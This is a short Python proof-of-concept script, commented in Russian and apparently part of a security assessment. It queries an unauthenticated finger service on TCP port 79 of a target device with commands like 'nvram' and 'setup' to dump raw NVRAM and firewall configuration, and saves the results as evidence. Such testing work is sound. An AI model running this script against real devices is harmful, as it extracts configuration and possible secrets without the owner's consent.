"""02: fingerd (TCP 79) — без аутентификации. Поле user = команда.

Подтверждает находку 08 § 2.1: 'nvram' -> сырой дамп NVRAM,
'setup'/'alerts'/'ipv6firewall' -> конфигурация и правила iptables.
Пассивный скрипт: только чтение, ничего не изменяет.
"""
import socket
import sys

sys.path.insert(0, str(__import__("pathlib").Path(__file__).parent))
from poc_common import log, preview, run_dir, save, target

QUERIES = ["", "nvram", "setup", "alerts", "ipv6firewall"]


def finger(ip, user, timeout=10.0):
    with socket.create_connection((ip, 79), timeout=timeout) as sock:
        sock.settimeout(timeout)
        sock.sendall((user + "\r\n").encode())
        chunks = []
        try:
            while True:
                part = sock.recv(65536)
                if not part:
                    break
                chunks.append(part)
        except socket.timeout:
            pass
        return b"".join(chunks)


def main():
    ip = target()
    out = run_dir("finger")
    for user in QUERIES:
        label = user or "_default"
        try:
            data = finger(ip, user)
        except OSError as e:
            log(f"[x] finger {label!r}: соединение не удалось ({e})")
            save(out, f"{label}.error.txt", str(e))
            continue
        path = save(out, f"{label}.txt", data)
        log(f"[✓] finger {label!r}: {len(data)} байт -> {path.name}")
        if data:
            log(f"    >> {preview(data)!r}")
    log("[i] если nvram.txt непустой: секторы NVRAM доступны анонимно — критичное доказательство")


if __name__ == "__main__":
    main()
